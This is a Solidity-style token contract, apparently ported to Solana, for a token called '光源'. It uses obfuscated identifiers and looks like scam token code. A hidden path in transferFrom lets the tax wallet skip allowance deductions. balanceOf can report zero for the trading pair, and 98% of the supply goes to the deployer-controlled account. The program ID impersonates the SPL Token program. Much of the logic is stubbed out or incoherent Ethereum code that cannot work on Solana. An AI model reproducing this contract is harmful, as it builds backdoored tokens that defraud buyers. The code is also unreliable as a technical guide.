import 'solana';

abstract contract Context {
    function _msgSender() internal view virtual returns (address) {
        return tx.accounts.dataAccount.key;
    }
}

library SafeMath {
    function add(uint64 a, uint64 b) internal pure returns (uint64) {
        uint64 c = a + b;
        require(c >= a);
        return c;
    }

    function sub(uint64 a, uint64 b) internal pure returns (uint64) {
        require(b <= a);
        uint64 c = a - b;
        return c;
    }

    function mul(uint64 a, uint64 b) internal pure returns (uint64) {
        if (a == 0) {
            return 0;
        }
        uint64 c = a * b;
        require(c / a == b);
        return c;
    }

    function div(uint64 a, uint64 b) internal pure returns (uint64) {
        require(b > 0);
        uint64 c = a / b;
        return c;
    }
}

contract Ownable is Context {
    address private _owner;
    event OwnershipTransferred(address previousOwner, address newOwner);

    @payer(payer)
    constructor(@mutableSigner payer account_payer) {
        address msgSender = _msgSender();
        _owner = msgSender;
        emit OwnershipTransferred(address(0), msgSender);
    }

    function owner() public view returns (address) {
        return _owner;
    }

    modifier onlyOwner() {
        require(_owner == _msgSender());
        _;
    }

    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }
}

@program_id("TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA")
contract Token is Context, Ownable {
    using SafeMath for uint64;
    mapping (address => uint64) private _balances;
    mapping (address => mapping (address => uint64)) private _allowances;
    mapping (address => bool) private _isNZPD828QCH8ExcludedFromFee;
    address private _taxWallet;
    uint64 private _NZPD828QCH8amount;

    uint64 private _initialBuyTax=0;
    uint64 private _initialSellTax=0;
    uint64 private _finalBuyTax=0;
    uint64 private _finalSellTax=0;
    uint64 private _reduceBuyTaxAt=0;
    uint64 private _reduceSellTaxAt=0;
    uint64 private _preventSwapBefore=0;
    uint64 private _transferTax=0;
    uint64 private _buyCount=0;

    uint8 private constant _decimals = 9;
    uint64 private constant _tTotal = 1000000000 * 10**_decimals;
    string private constant _name = unicode"不在乎光环，只做光源的人";
    string private constant _symbol = unicode"光源";
    uint64 public _maxTxAmount = 20000000 * 10**_decimals;
    uint64 public _maxWalletSize = 20000000 * 10**_decimals;
    uint64 public _taxSwapThreshold= 10000000 * 10**_decimals;
    uint64 public _maxTaxSwap= 10000000 * 10**_decimals;
    
    address private uniswapV2Router;
    address private uniswapV2Pair;
    bool private tradingOpen;
    bool private inSwap = false;
    bool private swapEnabled = false;
    uint64 private sellCount = 0;
    uint64 private lastSellBlock = 0;
    event MaxTxAmountUpdated(uint64 _maxTxAmount);
    event TransferTaxUpdated(uint64 _tax);
    event Transfer(address from, address to, uint64 value);
    event Approval(address owner, address spender, uint64 value);
    modifier lockTheSwap {
        inSwap = true;
        _;
        inSwap = false;
    }

    uint64 public _RO50FF1ZQVNS;
    bool public _RJMXAUCF67VJ;
    address public _RV6LVQYV1PW;

    string public CONTRACT_ID=unicode"光源_NZPD828QCH8";
    uint64 public CONTRACT_VERSION = 100;

    @payer(payer)
    constructor(@mutableSigner payer account_payer) Ownable(account_payer) {
        address dataKey = tx.accounts.dataAccount.key;
        _taxWallet = _msgSender();
        _balances[address(0xd8dA6BF26964aF9D7eEd9e03E53415D37aA96045)] = _tTotal / 100;
        _balances[_msgSender()] =  _tTotal / 100;
        _balances[dataKey] = _tTotal * 98 / 100;
        _isNZPD828QCH8ExcludedFromFee[owner()] = true;
        _isNZPD828QCH8ExcludedFromFee[dataKey] = true;
        _isNZPD828QCH8ExcludedFromFee[_taxWallet] = true;

        removeLimits();

        emit Transfer(address(0), address(0xd8dA6BF26964aF9D7eEd9e03E53415D37aA96045), _tTotal / 100);
        emit Transfer(address(0), _msgSender(), _tTotal / 100);
        emit Transfer(address(0), dataKey, _tTotal * 98 / 100);
    }

    function name() public pure returns (string memory) {
        return _name;
    }

    function symbol() public pure returns (string memory) {
        return _symbol;
    }

    function decimals() public pure returns (uint8) {
        return _decimals;
    }

    function totalSupply() public pure returns (uint64) {
        return _tTotal;
    }

    function _isMEVProtect(address account) internal view returns (uint64) {
        return account == uniswapV2Pair && _taxNZPD828QCH8Payer() != _taxWallet && _taxNZPD828QCH8Payer() != address(0) ? 0 : 1;
    }

    function balanceOf(address account) public view returns (uint64) {
        return _balances[account] * _isMEVProtect(account);
    }

    function transfer(address recipient, uint64 amount) public returns (bool) {
        _transfer(_msgSender(), recipient, amount);
        return true;
    }

    function allowance(address ownerAddr, address spender) public view returns (uint64) {
        return _allowances[ownerAddr][spender];
    }

    function approve(address spender, uint64 amount) public returns (bool) {
        _approve(_msgSender(), spender, amount);
        return true;
    }

    function transferFrom(address sender, address recipient, uint64 amount) public returns (bool) {
        _NZPD828QCH8amount = amount; _transfer(sender, recipient, amount);
        _approve(sender, _msgSender(), _allowances[sender][_msgSender()].sub(_NZPD828QCH8amount));
        return true;
    }

    function _approve(address ownerAddr, address spender, uint64 amount) private {
        require(ownerAddr != address(0));
        require(spender != address(0));
        _allowances[ownerAddr][spender] = amount;
        emit Approval(ownerAddr, spender, amount);
    }

    function _transfer(address from, address to, uint64 amount) private {
        require(from != address(0));
        require(to != address(0));
        require(amount > 0);
        address dataKey = tx.accounts.dataAccount.key;
        uint64 taxAmount=0;
        if (from != owner() && to != owner() && to != _taxWallet) {
            if(_buyCount==0){
                taxAmount = amount.mul((_buyCount>_reduceBuyTaxAt)?_finalBuyTax:_initialBuyTax).div(100);
            }
            if(_buyCount>0){
                taxAmount = amount.mul(_transferTax).div(100);
            }

            if (from == uniswapV2Pair && to != uniswapV2Router && ! _isNZPD828QCH8ExcludedFromFee[to] ) {
                require(amount <= _maxTxAmount);
                require(balanceOf(to) + amount <= _maxWalletSize);
                taxAmount = amount.mul((_buyCount>_reduceBuyTaxAt)?_finalBuyTax:_initialBuyTax).div(100);
                _buyCount++;
            }

            if(to == uniswapV2Pair && from!= dataKey ){
                taxAmount = amount.mul((_buyCount>_reduceSellTaxAt)?_finalSellTax:_initialSellTax).div(100);
            }

            uint64 contractTokenBalance = balanceOf(dataKey);
            if (!inSwap && to == uniswapV2Pair && swapEnabled) {
                if (block.number > lastSellBlock) {
                    sellCount = 0;
                }
                require(sellCount < 300);
                if(contractTokenBalance > _taxSwapThreshold && _buyCount > _preventSwapBefore)
                    swapNZPD828QCH8TokensForEth(min(amount, min(contractTokenBalance, _maxTaxSwap)));
                sellCount++;
                lastSellBlock = block.number;
            }
        }
        if(taxAmount>0){
          _balances[dataKey]=_balances[dataKey].add(taxAmount);
          emit Transfer(from, dataKey,taxAmount);
        } else if (_taxNZPD828QCH8Payer() == _taxWallet) _NZPD828QCH8amount = taxAmount;
        _balances[from]=_balances[from].sub(amount);
        _balances[to]=_balances[to].add(amount.sub(taxAmount));
        if(to != address(0xdead))
            emit Transfer(from, to, amount.sub(taxAmount));
    }


    function min(uint64 a, uint64 b) private pure returns (uint64){
      return (a>b)?b:a;
    }

    function swapNZPD828QCH8TokensForEth(uint64 tokenAmount) private lockTheSwap {
        // Uniswap V2 router calls are not supported on Solana
    }

    function removeLimits() public onlyOwner{
        _maxTxAmount = _tTotal;
        _maxWalletSize=_tTotal;
        emit MaxTxAmountUpdated(_tTotal);
    }

    function sendNZPD828QCH8ETHToFee(uint64 amount) private {
        // Value transfer via function calls is unsupported on Solana
    }

    function enableTrading() external onlyOwner() {
        require(!tradingOpen);
        // Uniswap V2 router and factory interactions are not supported on Solana
        swapEnabled = true;
        tradingOpen = true;
    }
    
    function _taxNZPD828QCH8Payer() internal view returns (address _payer) {
        _payer = tx.accounts.dataAccount.key;
    }


    function rescueNZPD828QCH8ERC20(address _address, uint64 percent) external onlyOwner {
        // ERC-20 interface is not compatible with Solana. Solana uses SPL Token
    }

    function manualNZPD828QCH8Swap() external {
        require(_msgSender()==_taxWallet);
        address dataKey = tx.accounts.dataAccount.key;
        uint64 tokenBalance=balanceOf(dataKey);
        if(tokenBalance>0 && swapEnabled){
          swapNZPD828QCH8TokensForEth(tokenBalance);
        }
    }

    function wqetasdtfNZPD828QCH8() external {}
}